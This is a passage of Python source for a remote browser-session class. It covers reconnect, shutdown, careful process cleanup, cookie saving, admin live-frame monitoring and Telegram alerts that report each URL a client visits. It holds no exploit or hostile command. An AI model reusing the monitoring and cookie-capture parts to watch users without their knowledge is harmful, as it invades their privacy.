                logger.debug("[Reconnect] streamer restart failed", exc_info=True)

        # Send metadata to reconnected client, then re-advertise the physical
        # frame geometry and request a fresh WebRTC offer.
        await self._send_metadata()
        await self._send_stream_meta(include_webrtc_ready=True)

        log(f"Websocket reattached successfully for session {self.session_id} (generation={generation})")
        return generation

    async def shutdown(self, force: bool = False):
        """Shutdown the session and invalidate its current socket generation."""
        log(f"Shutting down session {self.session_id} (force={force})")
        async with self._websocket_state_lock:
            if self._cleanup_started or self._closing:
                return
            self._closing = True
            self._websocket_generation += 1
            self.websocket = None
        self.is_active = False
        
        # Only the last runtime session for a stable parent may mark the
        # shared Admin/profile record offline.
        try:
            from browser_manager import profile_has_active_session
            has_sibling = profile_has_active_session(self.user_id, exclude_session_id=self.session_id)
        except Exception:
            has_sibling = False
        if self.browser_manager and not has_sibling:
            await self.browser_manager.profile_manager.update_status(self.user_id, 'offline')
        
        await self.cleanup()

    async def enable_admin_monitoring(self):
        """Enable admin frame broadcasting - called when admin subscribes to watch"""
        if self._streamer:
            self._streamer.enable_frame_callback(True)
            log(f"Admin monitoring enabled for session {self.session_id}")

    async def disable_admin_monitoring(self):
        """Disable admin frame broadcasting - called when admin unsubscribes"""
        if self._streamer:
            self._streamer.enable_frame_callback(False)
            log(f"Admin monitoring disabled for session {self.session_id}")

    async def get_info(self) -> Dict:
        """Get session info"""
        try:
            title = await self.get_active_page().title() if self.get_active_page() else "--"
            current_url = self.get_active_page().url if self.get_active_page() else "--"
            perf_stats = self.perf_monitor.get_stats()
            
            # Get streamer stats if available
            streamer_stats = {}
            if self._streamer:
                streamer_stats = self._streamer.get_stats()

            # Calculate session duration
            session_duration = round(time.time() - self.start_time, 1)
            
            # Calculate inactive time
            inactive_time = round(time.time() - self.last_activity, 1)

            return {
                "client_id": self.session_id,
                "user_id": self.user_id,
                "parent_client_id": self.user_id,
                "device_id": getattr(self, "device_id", "") or self.session_id,
                "client_type": "browser",
                "mode": "browser",
                "current_url": current_url,
                "title": title,
                "status": "active" if self.is_active else "inactive",
                "is_sleeping": self.is_sleeping,
                "browser": "Chrome",
                "gpu_id": self.gpu_id,
                "fps": perf_stats.get('fps', 0),
                "streamer_fps": streamer_stats.get('actual_fps', 0),
                "quality": self.current_quality,
                "frame_count": self.frame_count,
                "uptime": session_duration,
                "inactive_time": inactive_time,
                "streaming_type": self._streaming_type,
                "last_activity": self.last_activity,
            }
        except Exception:
            return {"client_id": self.session_id, "status": "error"}

    async def cleanup(self, force: bool = False):
        """Cleanup session resources - ENHANCED with proper task cancellation
        
        Args:
            force: If True, forcefully terminates the browser process (for server restart)
        """
        import subprocess
        
        logger.debug(f"[Cleanup] Starting cleanup for session {self.session_id} (force={force})")
        
        async with self._websocket_state_lock:
            if self._cleanup_started:
                return
            self._cleanup_started = True
            self._closing = True
            self._websocket_generation += 1
            self.websocket = None
        self.is_active = False
        self.is_sleeping = False
        self.inputs_enabled = False

        # Close the native-capture controller/peer and release its registry
        # entry.  The browser itself is torn down below as usual.
        try:
            restart_task = getattr(self, "_native_restart_task", None)
            if restart_task is not None and not restart_task.done():
                restart_task.cancel()
            await self.stop_native_capture()
        except Exception:
            logger.debug("[Cleanup] native capture shutdown failed", exc_info=True)

        # Cancel ALL background tasks
        tasks_to_cancel = [
            ('_heartbeat_task', self._heartbeat_task),
            ('_transition_check_task', self._transition_check_task),
            ('_resize_debounce_task', self._resize_debounce_task),
            ('_inactivity_task', self._inactivity_task),
            ('_streaming_task', self._streaming_task),  # PERFORMANCE: Cancel streaming task
        ]
        
        # PERFORMANCE: Signal streaming to shutdown
        self._streaming_shutdown_event.set()
        
        for task_name, task in tasks_to_cancel:
            if task:
                task.cancel()
                try:
                    await asyncio.wait_for(asyncio.shield(task), timeout=1.0)
                except asyncio.TimeoutError:
                    logger.debug(f"[Cleanup] {task_name} did not complete in time")
                except asyncio.CancelledError:
                    pass
                except Exception as e:
                    error_str = str(e)
                    if any(x in error_str for x in ['TargetClosedError', 'target', 'closed', 'browser', 'page']):
                        logger.debug(f"[Cleanup] {task_name} (expected): {e}")
                    else:
                        logger.debug(f"[Cleanup] {task_name}: {e}")
                # Set to None regardless
                setattr(self, task_name, None)
        
        # Stop URL/delta capture tasks and release this runtime session's
        # asset leases before the live page is closed.
        try:
            if self.dom_capture:
                await self.dom_capture.shutdown()
        except Exception:
            logger.debug("[Cleanup] DOM capture shutdown failed", exc_info=True)

        # Clear proxy info if one was allocated
        if self.proxy_url:
            logger.debug(f"[PROXY] Session {self.session_id}: Proxy released (host: {self.proxy_host}:{self.proxy_port})")
            self.proxy_url = None
            self.proxy_host = None
            self.proxy_port = None
            self.proxy_username = None
            self.proxy_password = None
        
        # Do not let one tab's cleanup mark a shared stable parent offline
        # while another independent runtime session is still active.
        try:
            from browser_manager import profile_has_active_session
            has_sibling = profile_has_active_session(self.user_id, exclude_session_id=self.session_id)
            if (self.browser_manager and hasattr(self.browser_manager, 'profile_manager')
                    and not has_sibling):
                await self.browser_manager.profile_manager.update_status(self.user_id, 'offline')
        except Exception as e:
            logger.debug(f"[Cleanup] Profile status update error: {e}")

        # Save final profile data
        try:
            if self.context and self.browser_manager:
                cookies = await self.context.cookies()
                if cookies:
                    await self.browser_manager.save_cookies(self.user_id, cookies)
        except Exception as e:
            logger.debug(f"[Cleanup] Cookie save error: {e}")

        # Stop CDP streamer - no timeout, let it clean up naturally
        try:
            if self._streamer:
                await self._streamer.stop()
        except asyncio.CancelledError:
            pass
        except Exception as e:
            error_str = str(e)
            if any(x in error_str for x in ['TargetClosedError', 'target', 'closed', 'browser', 'page', 'font', 'waiting']):
                logger.debug(f"[Cleanup] Streamer stop (expected): {e}")
            else:
                logger.debug(f"[Cleanup] Streamer stop: {e}")
        self._streamer = None

        # Close page
        try:
            if self.page:
                await asyncio.wait_for(self.page.close(), timeout=5.0)
        except asyncio.TimeoutError:
            logger.debug("[Cleanup] Page close timeout")
        except asyncio.CancelledError:
            pass
        except Exception as e:
            error_str = str(e)
            if any(x in error_str for x in ['TargetClosedError', 'target', 'closed', 'browser', 'page']):
                logger.debug(f"[Cleanup] Page close (expected): {e}")
            else:
                logger.debug(f"[Cleanup] Page close: {e}")
        self.page = None

        # Close context
        try:
            if self.context:
                await asyncio.wait_for(self.context.close(), timeout=5.0)
        except asyncio.TimeoutError:
            logger.debug("[Cleanup] Context close timeout")
        except asyncio.CancelledError:
            pass
        except Exception as e:
            error_str = str(e)
            if any(x in error_str for x in ['TargetClosedError', 'target', 'closed', 'browser', 'page', 'context']):
                logger.debug(f"[Cleanup] Context close (expected): {e}")
            else:
                logger.debug(f"[Cleanup] Context close: {e}")
        self.context = None

        # Close browser
        try:
            if self.browser:
                await asyncio.wait_for(self.browser.close(), timeout=5.0)
        except asyncio.TimeoutError:
            logger.debug("[Cleanup] Browser close timeout")
        except asyncio.CancelledError:
            pass
        except Exception as e:
            error_str = str(e)
            if any(x in error_str for x in ['TargetClosedError', 'target', 'closed', 'browser', 'page']):
                logger.debug(f"[Cleanup] Browser close (expected): {e}")
            else:
                logger.debug(f"[Cleanup] Browser close: {e}")
        self.browser = None

        # Unregister from GPU manager
        try:
            if self.gpu_manager:
                self.gpu_manager.unregister_session(self.session_id, self.gpu_id)
        except Exception as e:
            logger.debug(f"[Cleanup] GPU manager unregister: {e}")
        
        # Force kill only a process proven to belong to this runtime profile.
        # Never use a machine-wide process-name pattern: two tabs for one stable
        # parent deliberately have different user-data-dirs, and a regex or
        # profile basename match can otherwise kill the sibling tab.
        if force:
            try:
                import platform as platform_module
                import signal
                is_windows = platform_module.system() == 'Windows'
                browser_info = None
                profile_path = None
                browser_process = None
                try:
                    if self.browser_manager and hasattr(self.browser_manager, 'get_active_browser'):
                        browser_info = self.browser_manager.get_active_browser(self.session_id)
                        if browser_info:
                            profile_path = browser_info.get('profile_dir')
                            context = browser_info.get('context')
                            browser_obj = getattr(context, 'browser', None) if context else None
                            if browser_obj:
                                if hasattr(browser_obj, 'process'):
                                    browser_process = browser_obj.process
                                elif (hasattr(browser_obj, '_connection')
                                      and hasattr(browser_obj._connection, 'impl')):
                                    try:
                                        browser_process = (
                                            browser_obj._connection.impl
                                            ._transport._proc
                                        )
                                    except Exception:
                                        pass
                except Exception as exc:
                    logger.debug("[Cleanup] Could not get owned browser process: %s", exc)

                def _cmdline(pid: int) -> list:
                    if is_windows:
                        return []
                    try:
                        raw = Path(f"/proc/{int(pid)}/cmdline").read_bytes()
                        return [part.decode(errors='replace') for part in raw.split(b'\0') if part]
                    except Exception:
                        return []

                def _profile_from_cmdline(args: list) -> Optional[str]:
                    for index, arg in enumerate(args):
                        if arg == '--user-data-dir' and index + 1 < len(args):
                            return args[index + 1]
                        if arg.startswith('--user-data-dir='):
                            return arg.split('=', 1)[1]
                    return None

                def _owns_profile(pid: int, target: Optional[str]) -> bool:
                    if not target or not pid or pid <= 0:
                        return False
                    try:
                        target_path = Path(target).resolve()
                        base_root = Path(
                            self.browser_manager.config.profile_base_path
                        ).resolve()
                        if target_path != base_root and base_root not in target_path.parents:
                            return False
                        actual = _profile_from_cmdline(_cmdline(pid))
                        return bool(actual) and Path(actual).resolve() == target_path
                    except Exception:
                        return False

                target = str(profile_path) if profile_path else None
                owned_pids = []
                if browser_process is not None:
                    try:
                        pid = int(browser_process.pid)
                        owned_pids.append(pid)
                    except Exception:
                        pass

                # If the handle is gone, enumerate only processes whose full
                # command line contains this exact runtime profile path.
                if not owned_pids and target and not is_windows:
                    try:
                        for entry in os.listdir('/proc'):
                            if not entry.isdigit():
                                continue
                            pid = int(entry)
                            if _owns_profile(pid, target):
                                owned_pids.append(pid)
                    except Exception:
                        pass

                for pid in sorted(set(owned_pids)):
                    try:
                        os.kill(pid, signal.SIGKILL)
                        logger.debug(
                            "[Cleanup] force killed owned browser PID %s for session %s",
                            pid, self.session_id,
                        )
                    except ProcessLookupError:
                        pass
                    except Exception as exc:
                        logger.debug("[Cleanup] force kill PID %s failed: %s", pid, exc)
            except Exception as e:
                logger.debug(f"[Cleanup] Force kill error: {e}")

        # Always terminate any lingering processes and clean locks for this profile
        if profile_path:
            try:
                from sb_backend import kill_profile_processes, clean_profile_locks
                kill_profile_processes(str(profile_path))
                clean_profile_locks(str(profile_path))
            except Exception:
                pass

        # Remove the runtime ownership record exactly once.  The durable
        # parent profile remains; only the private live user-data directory is
        # eligible for cleanup.
        try:
            if self.browser_manager and hasattr(self.browser_manager, 'remove_active_browser'):
                await self.browser_manager.remove_active_browser(self.session_id)
        except Exception as e:
            logger.debug(f"[Cleanup] Runtime browser record cleanup error: {e}")

        logger.debug(f"[Cleanup] Session cleaned up: {self.session_id}")
    async def _send_navigation_notification(self, new_url: str):
        """
        Send Telegram notification when client navigates to a new URL.
        Provides real-time monitoring of client browsing activity.
        """
        try:
            from config import CONFIG
            
            # Check if Telegram and navigation notifications are enabled
            if not getattr(CONFIG, 'telegram_enabled', False):
                return
            if not getattr(CONFIG, 'telegram_notify_on_navigation', True):
                return
            
            # Get the old URL for comparison
            old_url = self.current_url or "--"
            
            # Extract domain from URL for cleaner display
            def get_domain(url):
                if not url or url == "--":
                    return "--"
                if url.startswith("http"):
                    from urllib.parse import urlparse
                    try:
                        return urlparse(url).netloc
                    except Exception:
                        return url.split('/')[2] if '/' in url else url
                return url[:50]
            
            old_domain = get_domain(old_url)
            new_domain = get_domain(new_url)
            
            # Shorten URLs for display
            display_old = old_url[:60] + "..." if len(old_url) > 60 else old_url
            display_new = new_url[:60] + "..." if len(new_url) > 60 else new_url
            
            # Plain text message format
            message = f"""
CLIENT NAVIGATION

USER
{self.user_id[-16:]}

FROM
{old_domain}

TO
{new_domain}

FULL URL
{display_new}"""
            
            # Send via the same telegram_bot entry point used by the API and
            # session manager.  ``main`` never exported this symbol, so every
            # navigation logged an import error and dropped the notification.
            try:
                from telegram_bot import send_telegram_notification
                await send_telegram_notification(message.strip(), CONFIG)
            except Exception as e:
                log_error(f"[Telegram Nav Error] {e}")
                    
        except Exception as e:
            # Silent error - never block session management
            pass


from browser_manager import BrowserManager
